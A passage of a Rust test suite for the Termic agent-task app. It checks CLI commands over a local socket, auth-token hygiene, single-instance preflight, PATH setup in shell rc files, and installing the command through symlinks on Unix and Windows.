            &req(Command::Archive { task: "nope".into(), project: None }, Some("tok")),
            &host,
        );
        assert_eq!(reply.error.unwrap().code, ErrorCode::NotFound);
        assert!(host.ops.lock().unwrap().is_empty());
    }

    // ── projects ─────────────────────────────────────────────────────

    #[test]
    fn project_list_reports_live_task_counts_sorted() {
        let mut host = StubHost::default();
        host.tasks[2].archived = true; // solo out
        let reply = handle(&req(Command::ProjectList, Some("tok")), &host);
        let Some(ReplyData::ProjectList(l)) = reply.data else { panic!("expected list, got {reply:?}") };
        let rows: Vec<(String, u32)> =
            l.projects.iter().map(|p| (p.name.clone(), p.tasks)).collect();
        assert_eq!(rows, vec![("api".into(), 1), ("web".into(), 1)]);
        assert_eq!(l.projects[0].default_agent, "claude");
    }

    #[test]
    fn project_add_goes_through_the_webview_and_reads_back() {
        let host = StubHost::default();
        host.script_rpc("project_add", Ok(serde_json::json!({ "projectId": "p2" })));
        let reply = handle(
            &req(Command::ProjectAdd { path: "/repo/api".into(), non_git: false, clone: None }, Some("tok")),
            &host,
        );
        let Some(ReplyData::ProjectAdd(a)) = reply.data else { panic!("expected add, got {reply:?}") };
        assert_eq!(a.project.name, "api");
        let calls = host.rpc_calls.lock().unwrap();
        assert_eq!(calls[0].0, "project_add");
        assert_eq!(calls[0].1["path"], "/repo/api");
    }

    #[test]
    fn project_add_is_idempotent_for_an_already_registered_path() {
        // The help promises "0 registered (or already registered)";
        // agents defensively add before creating tasks.
        let host = StubHost::default();
        host.script_rpc("project_add", Err("project already added".into()));
        let reply = handle(
            &req(Command::ProjectAdd { path: "/repo/api".into(), non_git: false, clone: None }, Some("tok")),
            &host,
        );
        let Some(ReplyData::ProjectAdd(a)) = reply.data else { panic!("expected add, got {reply:?}") };
        assert_eq!(a.project.name, "api");
        // A path that matches NO registered project still errors.
        let host = StubHost::default();
        host.script_rpc("project_add", Err("project already added".into()));
        let reply = handle(
            &req(Command::ProjectAdd { path: "/repo/unknown".into(), non_git: false, clone: None }, Some("tok")),
            &host,
        );
        assert_eq!(reply.error.expect("error").code, ErrorCode::Internal);
    }

    #[test]
    fn a_task_the_ui_never_loaded_reports_no_tab_count_but_keeps_its_state() {
        // The aggregate pushes an entry for every task, including ones
        // nobody has opened, where it knows nothing about the tabs. Read
        // as a count, that told `status` a task with durable tabs had none.
        // The state survives, because a task nobody opened genuinely has no
        // agent running: blanking it would make `status` say "unknown
        // (Termic UI did not answer)" about a UI that answered.
        let mut states = HashMap::new();
        states.insert(
            "w1".to_string(),
            TaskAgentState { usage: None, props: Default::default(),
                state: "inactive".into(),
                tabs: 0,
                queued: 0,
                capable: false,
                tab_states: Vec::new(),
                pane_tab_states: Vec::new(),
                hydrated: false,
            },
        );
        // Well inside the staleness cutoff, which cfg(test) shrinks.
        let snap = AgentSnapshot { states, age: Some(Duration::ZERO) };

        let work = cached_work_states(&snap, &["w1".to_string()]).unwrap();
        let projects = vec![project("p1", "web", "/repo/web")];
        let t = task("w1", "fix-auth", "p1", "/tasks/web/fix-auth");
        let summary = summarize(&t, &projects, std::slice::from_ref(&t), Some(&work), None);
        assert_eq!(
            summary.work_state.as_deref(),
            Some("inactive"),
            "an unloaded task has no live agent, which is a real answer",
        );
        assert_eq!(summary.open_tabs, None, "but its tab count is unknown, not zero");
        // The strip is unknown too, rather than an empty list.
        assert!(cached_tab_states(&snap, "w1").is_none());
    }

    #[test]
    fn cached_work_states_degrades_past_the_staleness_cutoff() {
        let fresh = AgentSnapshot {
            states: HashMap::from([(
                "w1".to_string(),
                TaskAgentState { usage: None, props: Default::default(), state: "working".into(), tabs: 2, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
            )]),
            age: Some(Duration::from_millis(1)),
        };
        let ids = vec!["w1".to_string()];
        let out = cached_work_states(&fresh, &ids).expect("fresh cache answers");
        assert_eq!(out["w1"].state, "working");
        // Stale: unknown (None), never frozen rows presented as live.
        let stale = AgentSnapshot { age: Some(CACHE_STALE_AFTER + Duration::from_millis(1)), ..fresh.clone() };
        assert!(cached_work_states(&stale, &ids).is_none());
        // Never pushed: unknown.
        let never = AgentSnapshot { age: None, ..fresh };
        assert!(cached_work_states(&never, &ids).is_none());
    }

    #[test]
    fn resolve_task_arg_rejects_project_without_task() {
        let host = StubHost::default();
        let (projects, tasks) = host.projects_tasks();
        let err = resolve_task_arg(&projects, &tasks, None, Some("web"), Some("/tasks/web/solo"))
            .unwrap_err();
        assert_eq!(err.code, ErrorCode::BadRequest);
    }

    #[test]
    fn project_add_maps_the_non_git_error_to_the_flag() {
        // The backend's message describes the GUI confirmation dialog;
        // the CLI's version of that confirmation is --non-git.
        let host = StubHost::default();
        host.script_rpc(
            "project_add",
            Err("/x/plain is not a git repo. Confirm adding it as a plain folder.".into()),
        );
        let reply = handle(
            &req(Command::ProjectAdd { path: "/x/plain".into(), non_git: false, clone: None }, Some("tok")),
            &host,
        );
        let err = reply.error.expect("error");
        assert_eq!(err.code, ErrorCode::BadRequest);
        assert!(err.message.contains("--non-git"), "{}", err.message);
        // With the flag, the choice is forwarded to the webview.
        let host = StubHost::default();
        host.script_rpc("project_add", Ok(serde_json::json!({ "projectId": "p2" })));
        let reply = handle(
            &req(Command::ProjectAdd { path: "/x/plain".into(), non_git: true, clone: None }, Some("tok")),
            &host,
        );
        assert!(reply.ok, "{reply:?}");
        assert_eq!(host.rpc_calls.lock().unwrap()[0].1["nonGit"], true);
    }

    #[test]
    fn project_remove_counts_tasks_and_kills_their_ptys_first() {
        let host = StubHost::default();
        host.script_rpc("project_remove", Ok(serde_json::Value::Null));
        let reply = handle(
            &req(Command::ProjectRemove { name: "web".into() }, Some("tok")),
            &host,
        );
        let Some(ReplyData::ProjectRemove(r)) = reply.data else { panic!("expected remove, got {reply:?}") };
        assert_eq!(r.name, "web");
        assert_eq!(r.removed_tasks, 2);
        let ops = host.ops.lock().unwrap();
        assert_eq!(
            *ops,
            vec!["detach:w1:archived", "kill:w1", "detach:w3:archived", "kill:w3", "rpc:project_remove"]
        );
        // Unknown project: clean error, no kills, no RPC.
        drop(ops);
        let host = StubHost::default();
        let reply = handle(
            &req(Command::ProjectRemove { name: "nope".into() }, Some("tok")),
            &host,
        );
        assert_eq!(reply.error.unwrap().code, ErrorCode::NotFound);
        assert!(host.ops.lock().unwrap().is_empty());
    }

    // ── project list: each project's type and members (v24) ──────────

    #[test]
    fn project_list_reports_each_projects_type_and_a_multi_projects_members() {
        let host = multi_host(false);
        let Some(ReplyData::ProjectList(l)) = handle(&req(Command::ProjectList, Some("tok")), &host).data else { panic!() };
        let mono = l.projects.iter().find(|p| p.name == "mono").unwrap();
        assert_eq!(mono.project_type, "multi");
        let rows: Vec<_> = mono.members.iter().map(|m| (m.name.as_str(), m.root_path.as_str(), m.non_git)).collect();
        assert_eq!(rows, [("api", "/src/api", false), ("Web", "/src/web", false), ("docs", "/src/docs", true)]);
        let web = l.projects.iter().find(|p| p.name == "web").unwrap();
        assert_eq!((web.project_type.as_str(), web.members.len()), ("single", 0));
    }

    // ── streamed replies over the real socket ────────────────────────

    #[test]
    fn socket_streams_wait_events_before_the_final_reply() {
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let (sock, _guard) = spawn_server(host);
        let mut stream = proto::local::connect(&sock).unwrap();
        proto::write_msg(&mut stream, &req(wait_cmd("solo", None), Some("tok"))).unwrap();
        let mut reader = BufReader::new(stream);
        let mut saw_state = false;
        loop {
            let line = proto::read_line(&mut reader).unwrap().expect("line");
            match proto::parse_stream_line(&line).unwrap() {
                proto::StreamLine::Event(ev) => {
                    if ev.event == "state" {
                        assert_eq!(ev.state.as_deref(), Some("done"));
                        saw_state = true;
                    }
                }
                proto::StreamLine::Done(reply) => {
                    assert!(reply.ok, "{reply:?}");
                    assert!(matches!(reply.data, Some(ReplyData::Wait(_))));
                    break;
                }
            }
        }
        assert!(saw_state, "a state event precedes the reply");
    }

    // ── project resolution for new ───────────────────────────────────

    #[test]
    fn resolve_project_for_new_prefers_worktree_then_longest_root() {
        let host = StubHost::default();
        let (projects, tasks) = host.projects_tasks();
        // Inside a worktree of api's task: api wins.
        let p = resolve_project_for_new(&projects, &tasks, &host, Some("/tasks/api/fix-auth/deep"))
            .unwrap();
        assert_eq!(p.id, "p2");
        // Inside a registered root: that project.
        let p = resolve_project_for_new(&projects, &tasks, &host, Some("/repo/web/src")).unwrap();
        assert_eq!(p.id, "p1");
        // No cwd at all: told to use --project.
        let err = resolve_project_for_new(&projects, &tasks, &host, None).unwrap_err();
        assert_eq!(err.code, ErrorCode::NotFound);
        assert!(err.message.contains("--project"));
    }

    #[test]
    fn status_and_wait_resolve_from_cwd_like_open() {
        let host = StubHost::default();
        host.push_states(&[(
            "w3",
            TaskAgentState { usage: None, props: Default::default(), state: "done".into(), tabs: 1, queued: 0, capable: true, tab_states: vec![], pane_tab_states: vec![], hydrated: true },
        )]);
        let status = handle(
            &req(
                Command::Status { task: None, project: None, cwd: Some("/tasks/web/solo/src".into()) },
                Some("tok"),
            ),
            &host,
        );
        let Some(ReplyData::Status(s)) = status.data else { panic!("expected status, got {status:?}") };
        assert_eq!(s.task.summary.name, "solo");
        let wait = handle(
            &req(
                Command::Wait { task: None, project: None, timeout_ms: None, tab: None, cwd: Some("/tasks/web/solo".into()) },
                Some("tok"),
            ),
            &host,
        );
        let Some(ReplyData::Wait(w)) = wait.data else { panic!("expected wait, got {wait:?}") };
        assert_eq!(w.task_id, "w3");
        // Nowhere: a clear name-the-task error, not a resolution puzzle.
        let miss = handle(
            &req(Command::Status { task: None, project: None, cwd: Some("/elsewhere".into()) }, Some("tok")),
            &host,
        );
        let err = miss.error.expect("error");
        assert_eq!(err.code, ErrorCode::NotFound);
        assert!(err.message.contains("name the task"), "{}", err.message);
    }

    // ── token hygiene ────────────────────────────────────────────────

    #[test]
    fn token_is_long_random_and_never_in_the_app_env() {
        let t1 = mint_token();
        let t2 = mint_token();
        assert_ne!(t1, t2);
        assert!(t1.len() >= 32, "128+ bits required, got {} chars", t1.len());
        // The app-env invariant pty_spawn depends on: the token must
        // never appear in this process's environment, under any name.
        // (Textual assertion for ABSENCE, per the testing rules.)
        for (k, v) in std::env::vars() {
            assert_ne!(v, t1, "token leaked into env var {k}");
            assert!(
                !k.eq_ignore_ascii_case("TERMIC_CLI_TOKEN"),
                "a token-shaped env var exists: {k}"
            );
        }
    }

    #[cfg(unix)]
    #[test]
    fn token_file_is_0600() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let p = dir.path().join(proto::TOKEN_FILE);
        // Pre-existing file with sloppy permissions must be replaced.
        std::fs::write(&p, "old").unwrap();
        std::fs::set_permissions(&p, std::fs::Permissions::from_mode(0o644)).unwrap();
        write_token_file(&p, "newtoken").unwrap();
        let mode = std::fs::metadata(&p).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o600);
        assert_eq!(std::fs::read_to_string(&p).unwrap(), "newtoken");
    }

    // ── real-socket integration (stub host, no app) ──────────────────

    fn spawn_server(host: StubHost) -> (PathBuf, tempfile::TempDir) {
        let dir = tempfile::tempdir().unwrap();
        let sock = dir.path().join(proto::SOCKET_FILE);
        let listener = proto::local::bind(&sock).unwrap();
        let host: Arc<dyn CliHost> = Arc::new(host);
        std::thread::spawn(move || serve_listener(listener, host));
        (sock, dir)
    }

    fn roundtrip_on(sock: &Path, req: &Request) -> Reply {
        let mut stream = proto::local::connect(sock).unwrap();
        proto::write_msg(&mut stream, req).unwrap();
        let mut reader = BufReader::new(stream);
        proto::read_msg::<_, Reply>(&mut reader).unwrap().unwrap()
    }

    /// Like `spawn_server` but keeps a concrete handle to the host so a
    /// test can observe side effects (e.g. raise_window calls).
    fn spawn_server_arc(host: StubHost) -> (PathBuf, tempfile::TempDir, Arc<StubHost>) {
        let dir = tempfile::tempdir().unwrap();
        let sock = dir.path().join(proto::SOCKET_FILE);
        let listener = proto::local::bind(&sock).unwrap();
        let arc = Arc::new(host);
        let dynamic: Arc<dyn CliHost> = arc.clone();
        std::thread::spawn(move || serve_listener(listener, dynamic));
        (sock, dir, arc)
    }

    #[cfg(unix)]
    #[test]
    fn a_restarting_owner_stops_answering_once_it_releases_its_socket() {
        let (sock, _guard) = spawn_server(StubHost::default());
        assert!(live_owner(&sock).is_some(), "the owner answers before the restart");
        release_socket_at(&sock);
        // Still running (its listener thread is alive), yet nobody can find it.
        assert!(live_owner(&sock).is_none());
    }

    // The ordering `quit` depends on: the client must GET its reply, and only
    // then may the app tear down. Get this backwards and a successful quit is
    // reported as CONNECTION_LOST (exit 8). Exercised over a real socket
    // because the bug lives in serve_conn, not in handle_request.
    #[test]
    fn quit_replies_before_it_tears_the_app_down() {
        let (sock, _guard, host) = spawn_server_arc(StubHost {
            live_agents: (1, 2),
            ..Default::default()
        });
        let reply = roundtrip_on(&sock, &req(Command::Quit { commit: true }, Some("tok")));
        // The reply arrived at all: that is the property under test.
        assert!(reply.ok, "{reply:?}");
        let Some(ReplyData::Quit(q)) = reply.data else { panic!("expected quit, got {reply:?}") };
        assert!(q.quitting);
        assert_eq!(q.live_agents, 2);
        // ...and teardown followed it.
        let mut fired = false;
        for _ in 0..100 {
            if *host.quit_calls.lock().unwrap() == 1 {
                fired = true;
                break;
            }
            std::thread::sleep(Duration::from_millis(10));
        }
        assert!(fired, "reply was delivered but the app never tore down");
    }

    #[test]
    fn preflight_raises_a_live_sibling_and_ignores_a_dead_socket() {
        let (sock, guard, host) = spawn_server_arc(StubHost::default());
        // A live sibling answers hello, so the preflight raises it and
        // reports true (the second instance should exit). raise_existing
        // reads the raise reply, so the raise_window call has already run.
        assert!(raise_existing(&sock, None));
        assert_eq!(*host.raised.lock().unwrap(), 1);
        // No server behind the path: not a live sibling, so we would bind.
        let dead = guard.path().join("nobody.sock");
        assert!(!raise_existing(&dead, None));
    }

    // GH #192: the same preflight, but this process was launched BY a
    // `termic://` link. The link has to reach the sibling that survives,
    // otherwise it dies with the process we are about to exit and the user
    // sees a window come forward with nothing in it.
    #[test]
    fn preflight_hands_its_deep_link_to_the_live_sibling() {
        let (sock, _guard, host) = spawn_server_arc(StubHost::default());
        let url = "termic://new?project=web&p=hello";
        assert!(raise_existing(&sock, Some(url)));
        assert_eq!(*host.deep_links.lock().unwrap(), vec![url.to_string()]);
        // Still raises: the link is useless behind another window.
        assert_eq!(*host.raised.lock().unwrap(), 1);
    }

    // The relaunch after an update: the old process still answers while it
    // exits. The wait must end as soon as it stops answering, and must give
    // up on one that never does rather than hang the launch.
    #[test]
    fn a_relaunch_waits_for_the_exiting_owner_and_no_longer() {
        let (sock, _guard, _host) = spawn_server_arc(StubHost::default());
        let gone = sock.clone();
        std::thread::spawn(move || {
            std::thread::sleep(Duration::from_millis(300));
            // The owner going away: nothing answers at this path any more.
            let _ = std::fs::remove_file(gone);
        });
        let t = std::time::Instant::now();
        wait_for_owner_to_exit(&sock, Duration::from_secs(10));
        assert!(live_owner(&sock).is_none());
        assert!(t.elapsed() < Duration::from_secs(5), "waited {:?} after the owner left", t.elapsed());

        let (stays, _guard2, _host2) = spawn_server_arc(StubHost::default());
        let t = std::time::Instant::now();
        wait_for_owner_to_exit(&stays, Duration::from_millis(400));
        assert!(t.elapsed() >= Duration::from_millis(400));
        assert!(live_owner(&stays).is_some(), "an owner that stays still owns it");
    }

    #[test]
    fn preflight_treats_a_stale_socket_file_as_no_sibling() {
        // A leftover socket FILE with nothing listening (crash) must not
        // be mistaken for a live instance: connect() fails fast.
        let dir = tempfile::tempdir().unwrap();
        let stale = dir.path().join(proto::SOCKET_FILE);
        let listener = proto::local::bind(&stale).unwrap();
        drop(listener); // socket file may linger, but nothing listens
        assert!(!raise_existing(&stale, None));
    }

    #[test]
    fn socket_serves_hello_and_authenticated_list() {
        let (sock, _guard) = spawn_server(StubHost::default());
        let hello = roundtrip_on(&sock, &req(Command::Hello, None));
        assert!(hello.ok);
        let list = roundtrip_on(&sock, &req(Command::List { project: None, quiet: false }, Some("tok")));
        assert!(list.ok);
        let denied = roundtrip_on(&sock, &req(Command::List { project: None, quiet: false }, Some("bad")));
        assert_eq!(denied.error.unwrap().code, ErrorCode::Auth);
    }

    #[test]
    fn socket_handles_multiple_requests_per_connection() {
        let (sock, _guard) = spawn_server(StubHost::default());
        let mut stream = proto::local::connect(&sock).unwrap();
        proto::write_msg(&mut stream, &req(Command::Hello, None)).unwrap();
        proto::write_msg(&mut stream, &req(Command::List { project: None, quiet: false }, Some("tok")))
            .unwrap();
        let mut reader = BufReader::new(stream);
        let first: Reply = proto::read_msg(&mut reader).unwrap().unwrap();
        let second: Reply = proto::read_msg(&mut reader).unwrap().unwrap();
        assert!(matches!(first.data, Some(ReplyData::Hello(_))));
        assert!(matches!(second.data, Some(ReplyData::List(_))));
    }

    /// The gate, stated as the three cases that must behave differently.
    ///
    /// The bug this exists for: `cli_enabled` defaults true, the toggle
    /// rendered on, and nothing ever created the link, so a fresh Mac had a
    /// settings row promising a command that did not exist.
    #[test]
    fn the_auto_install_runs_once_and_never_resurrects_a_removed_link() {
        // Case 1: fresh profile, CLI on, never installed -> install.
        let mut fresh = crate::Settings { cli_enabled: true, cli_user_link_installed: false, ..Default::default() };
        assert!(should_auto_install(&fresh));

        // Case 2: the marker is set the moment it has been TRIED, so a second
        // launch does nothing. Retrying every launch would be the same thing
        // as "install whenever missing", and missing is what a deliberate
        // deletion looks like.
        fresh.cli_user_link_installed = true;
        assert!(!should_auto_install(&fresh), "must never run twice");

        // Case 3: the user turned the CLI off. Installing a command for a
        // disabled feature is worse than not having one.
        let off = crate::Settings { cli_enabled: false, cli_user_link_installed: false, ..Default::default() };
        assert!(!should_auto_install(&off));
    }

    /// Per shell, because the syntax is not shared. An `export PATH=` written
    /// into a fish config is a syntax error the user meets in their next
    /// terminal rather than here, where we could have told them.
    #[test]
    fn the_path_line_matches_the_shell_that_will_read_it() {
        let dir = Path::new("/Users/u/.local/bin");

        let (rc, line) = shell_rc_and_line("/bin/zsh", dir);
        assert!(rc.ends_with(".zshrc"), "{}", rc.display());
        assert_eq!(line, "export PATH=\"/Users/u/.local/bin:$PATH\"");

        // macOS runs Terminal.app as a LOGIN shell, and bash reads only
        // .bash_profile for one. `.bashrc` is the usual Linux answer and it
        // silently does nothing here.
        let (rc, line) = shell_rc_and_line("/bin/bash", dir);
        assert!(rc.ends_with(".bash_profile"), "{}", rc.display());
        assert!(line.starts_with("export PATH="));

        // fish takes neither the syntax nor the filename.
        let (rc, line) = shell_rc_and_line("/opt/homebrew/bin/fish", dir);
        assert!(rc.ends_with("config.fish"), "{}", rc.display());
        assert_eq!(line, "fish_add_path /Users/u/.local/bin");

        // An unknown shell gets the POSIX answer rather than nothing.
        let (_, line) = shell_rc_and_line("/usr/bin/ksh", dir);
        assert!(line.starts_with("export PATH="));
    }

    /// Appending twice is the failure this has to prevent, and "twice" has
    /// more spellings than our own.
    #[cfg(unix)] // unix paths / tools; the Windows behaviour differs by design
    #[test]
    fn an_rc_that_already_has_the_dir_is_left_alone() {
        let home = dirs::home_dir().unwrap_or_default();
        let dir = home.join(".local/bin");
        let literal = dir.display().to_string();

        assert!(!rc_already_has("export EDITOR=vim\n", &dir), "unrelated rc");

        // Ours.
        assert!(rc_already_has(&format!("{PATH_MARKER}\nexport PATH=\"{literal}:$PATH\"\n"), &dir));

        // Theirs, in each of the three spellings a shell treats as the same
        // directory. A duplicate under a hand-written line is still a
        // duplicate, and it is the one a user notices and blames us for.
        assert!(rc_already_has(&format!("export PATH=\"{literal}:$PATH\"\n"), &dir), "literal");
        assert!(rc_already_has("export PATH=\"$HOME/.local/bin:$PATH\"\n", &dir), "$HOME form");
        assert!(rc_already_has("export PATH=\"~/.local/bin:$PATH\"\n", &dir), "tilde form");
        assert!(rc_already_has("fish_add_path $HOME/.local/bin\n", &dir), "fish form");

        // A COMMENTED-OUT line is not a working PATH entry. Treating it as
        // one would leave the user with a command that still does not
        // resolve and an app insisting it already fixed it.
        assert!(!rc_already_has("# export PATH=\"$HOME/.local/bin:$PATH\"\n", &dir));
    }

    /// Against real files, because this writes into a dotfile the user wrote
    /// and the failure mode is silent corruption rather than an error.
    #[test]
    fn appending_the_path_line_never_corrupts_the_users_rc() {
        let dir = std::env::temp_dir().join(format!("termic-rc-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let rc = dir.join(".zshrc");
        let bin = dirs::home_dir().unwrap_or_default().join(".local/bin");
        let line = format!("export PATH=\"{}:$PATH\"", bin.display());

        // A dotfile whose last line has NO trailing newline. Appending
        // straight onto it would splice the export onto the end of the alias.
        std::fs::write(&rc, "export EDITOR=vim\nalias ll=\"ls -la\"").unwrap();
        append_path_line(&rc, &line, &bin).unwrap();
        let after = std::fs::read_to_string(&rc).unwrap();
        assert!(after.contains("alias ll=\"ls -la\"\n"), "spliced the last line: {after:?}");
        assert!(after.contains(PATH_MARKER));
        assert!(after.trim_end().ends_with(&line), "{after:?}");

        // Running it again must change nothing: the button is clickable twice
        // and a second PATH entry on every click is what users notice.
        let msg = append_path_line(&rc, &line, &bin).unwrap();
        assert_eq!(std::fs::read_to_string(&rc).unwrap(), after, "appended twice");
        assert!(msg.contains("already"), "{msg}");

        // A shell with no rc file yet gets one created rather than an error.
        let fresh = dir.join("config/fish/config.fish");
        append_path_line(&fresh, "fish_add_path x", &bin).unwrap();
        assert!(fresh.exists());

        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn install_name_is_build_aware() {
        // In this test binary cfg!(debug_assertions) is true, so the name
        // is the dev one - which is exactly the invariant we want (a
        // debug build installs `termic-dev` against its own termic_dev
        // socket, never colliding with a release `termic`).
        assert_eq!(install_name(), "termic-dev");
        // The release arm is unreachable here. What it must NOT do is
        // vary by bundle: the shipped app and `make local` share one data
        // dir, one socket and one running instance, so they must also
        // share one command name.
        assert!(!LEGACY_NAMES.contains(&install_name()));
        assert!(LEGACY_NAMES.contains(&"termic-beta"));
    }

    #[test]
    fn reconcile_never_resurrects_a_removed_command() {
        // Nothing of ours installed anywhere: the user removed it (or
        // never enabled the CLI), and a launch must not hand it back.
        assert_eq!(reconcile_target("termic", None, &[]), None);
    }

    #[test]
    fn reconcile_keeps_the_directory_it_is_installed_in() {
        let sys = PathBuf::from("/usr/local/bin/termic");
        assert_eq!(reconcile_target("termic", Some(sys.clone()), &[]), Some(sys));
        let user = PathBuf::from("/Users/x/.local/bin/termic");
        assert_eq!(reconcile_target("termic", Some(user.clone()), &[]), Some(user));
    }

    #[test]
    fn reconcile_migrates_a_legacy_name_in_place() {
        // The `termic-beta` install this unification replaces: same
        // directory, new name, and the old one is pruned by the caller.
        let legacy = vec![PathBuf::from("/Users/x/.local/bin/termic-beta")];
        assert_eq!(
            reconcile_target("termic", None, &legacy),
            Some(PathBuf::from("/Users/x/.local/bin/termic"))
        );
        let sys = vec![PathBuf::from("/usr/local/bin/termic-beta")];
        assert_eq!(
            reconcile_target("termic", None, &sys),
            Some(PathBuf::from("/usr/local/bin/termic"))
        );
    }

    #[test]
    fn reconcile_prefers_an_existing_current_name_over_a_legacy_one() {
        let cur = PathBuf::from("/usr/local/bin/termic");
        let legacy = vec![PathBuf::from("/Users/x/.local/bin/termic-beta")];
        assert_eq!(reconcile_target("termic", Some(cur.clone()), &legacy), Some(cur));
    }

    // Unix only: the copy exists for a Linux AppImage and nowhere else.
    #[cfg(unix)]
    #[test]
    fn the_appimage_sidecar_copy_is_made_once_and_refreshed_when_it_changes() {
        let tmp = tempfile::tempdir().unwrap();
        let src = tmp.path().join("mount/usr/bin/termic-cli");
        std::fs::create_dir_all(src.parent().unwrap()).unwrap();
        std::fs::write(&src, b"v1").unwrap();
        let dst = tmp.path().join("data/bin/termic-cli");

        // First launch: the directory does not exist yet.
        assert_eq!(copy_if_changed(&src, &dst).unwrap(), dst);
        assert_eq!(std::fs::read(&dst).unwrap(), b"v1");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&dst).unwrap().permissions().mode();
            assert_eq!(mode & 0o111, 0o111, "the copy must be executable: {mode:o}");
        }

        // Same content: left alone, down to the inode. An agent may be
        // executing it, and a rewrite per launch would be churn for nothing.
        #[cfg(unix)]
        let before = { use std::os::unix::fs::MetadataExt; std::fs::metadata(&dst).unwrap().ino() };
        copy_if_changed(&src, &dst).unwrap();
        #[cfg(unix)]
        { use std::os::unix::fs::MetadataExt; assert_eq!(std::fs::metadata(&dst).unwrap().ino(), before); }

        // An updated app ships a different sidecar, same length or not.
        std::fs::write(&src, b"v2").unwrap();
        copy_if_changed(&src, &dst).unwrap();
        assert_eq!(std::fs::read(&dst).unwrap(), b"v2");
        assert!(!dst.with_extension("new").exists(), "no .new dropping left behind");
        // And the link check that keeps `termic` on PATH still knows it is ours.
        assert_eq!(dst.file_name().unwrap(), "termic-cli");
    }

    #[cfg(unix)] // unix paths / tools; the Windows behaviour differs by design
    #[test]
    fn symlink_atomic_replaces_without_a_gap() {
        let tmp = tempfile::tempdir().unwrap();
        let a = tmp.path().join("termic-cli");
        let b = tmp.path().join("other-termic-cli");
        std::fs::write(&a, b"a").unwrap();
        std::fs::write(&b, b"b").unwrap();
        let link = tmp.path().join("termic");
        symlink_atomic(&a, &link).unwrap();
        assert_eq!(std::fs::read_link(&link).unwrap(), a);
        // Repoint an EXISTING link (the launch-reconcile case).
        symlink_atomic(&b, &link).unwrap();
        assert_eq!(std::fs::read_link(&link).unwrap(), b);
        // No temp droppings left behind.
        let strays: Vec<_> = std::fs::read_dir(tmp.path())
            .unwrap()
            .filter_map(|e| e.ok())
            .map(|e| e.file_name().to_string_lossy().into_owned())
            .filter(|n| n.contains(".tmp"))
            .collect();
        assert!(strays.is_empty(), "left temp links behind: {strays:?}");
    }

    #[cfg(unix)]
    #[test]
    fn prune_legacy_links_leaves_foreign_files_alone() {
        // `replaceable` is the only thing standing between a prune and
        // somebody else's binary: a real file (not a symlink of ours) is
        // never touched, however the name matches. Same guard is what
        // stops the migration writing over a foreign `termic`, where the
        // target path is derived rather than found.
        let tmp = tempfile::tempdir().unwrap();
        for name in ["termic-beta", "termic"] {
            let foreign = tmp.path().join(name);
            std::fs::write(&foreign, b"#!/bin/sh\necho not ours\n").unwrap();
            assert!(!replaceable(&foreign).unwrap(), "{name} looked replaceable");
            assert!(foreign.exists());
        }
        // A symlink to something that is not a `termic-cli` is equally
        // not ours (an older install pointing elsewhere, a user's own).
        let other = tmp.path().join("some-other-binary");
        std::fs::write(&other, b"x").unwrap();
        let link = tmp.path().join("termic-link");
        std::os::unix::fs::symlink(&other, &link).unwrap();
        assert!(!replaceable(&link).unwrap());
    }

    #[cfg(unix)]
    #[test]
    fn install_targets_use_the_name() {
        let t = install_targets("termic-dev");
        assert_eq!(t[0], PathBuf::from("/usr/local/bin/termic-dev"));
        assert!(t.iter().any(|p| p.ends_with(".local/bin/termic-dev")));
    }

    #[cfg(windows)]
    #[test]
    fn windows_install_targets_are_exes_in_directories_of_our_own() {
        // `replaceable` treats any file at a target as ours, which only
        // holds while no target sits in a directory other tools install to.
        let t = install_targets("termic-dev");
        assert!(t.len() == 2, "{t:?}");
        assert!(t[0].ends_with(r"Termic\bin\termic-dev.exe"), "{t:?}");
        assert!(t[1].ends_with(r"bin\termic-dev.exe"), "{t:?}");
        assert!(!t[1].to_string_lossy().contains(".local"), "{t:?}");
    }

    #[cfg(windows)]
    #[test]
    fn a_windows_copy_is_replaced_in_place_and_knows_when_it_is_stale() {
        let tmp = tempfile::tempdir().unwrap();
        let src = tmp.path().join("termic-cli.exe");
        let dst = tmp.path().join("termic.exe");
        std::fs::write(&src, b"v1").unwrap();
        assert!(!up_to_date(&dst, &src), "an absent command is not current");
        symlink_replacing(&src, &dst).unwrap();
        assert!(up_to_date(&dst, &src));
        assert!(replaceable(&dst).unwrap());

        // An app update: a different sidecar. The launch reconcile must see
        // it and put the new one in place of the old.
        std::fs::write(&src, b"version two").unwrap();
        assert!(!up_to_date(&dst, &src));
        symlink_atomic(&src, &dst).unwrap();
        assert_eq!(std::fs::read(&dst).unwrap(), b"version two");
        assert!(up_to_date(&dst, &src));

        let mut left: Vec<_> = std::fs::read_dir(tmp.path())
            .unwrap()
            .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
            .collect();
        left.sort();
        assert_eq!(left, ["termic-cli.exe", "termic.exe"], "no .new / .old droppings");
    }

    #[cfg(windows)]
    #[test]
    fn a_running_windows_command_is_still_replaced() {
        // An agent parked in `termic wait` holds the exe open. Windows
        // refuses to overwrite it, which is why the old one is renamed aside.
        let tmp = tempfile::tempdir().unwrap();
        let dst = tmp.path().join("termic.exe");
        std::fs::copy(std::env::var("ComSpec").unwrap(), &dst).unwrap();
        let mut child = std::process::Command::new(&dst)
            .args(["/c", "pause"])
            .stdin(std::process::Stdio::piped())
            .stdout(std::process::Stdio::null())
            .spawn()
            .unwrap();
        let src = tmp.path().join("termic-cli.exe");
        std::fs::write(&src, b"new").unwrap();
        let replaced = symlink_atomic(&src, &dst);
        let _ = child.kill();
        let _ = child.wait();
        replaced.unwrap();
        assert_eq!(std::fs::read(&dst).unwrap(), b"new");
    }

    #[cfg(windows)]
    #[test]
    fn the_path_script_appends_once_and_keeps_references_unexpanded() {
        // Against a scratch key, never the real environment. The two things
        // that go wrong quietly: a second click adding a second entry, and
        // an existing `%USERPROFILE%` entry being flattened into a literal.
        let key = format!(r"Software\termic-test-{}", std::process::id());
        let full = format!(r"HKCU\{key}");
        let reg = |args: &[&str]| {
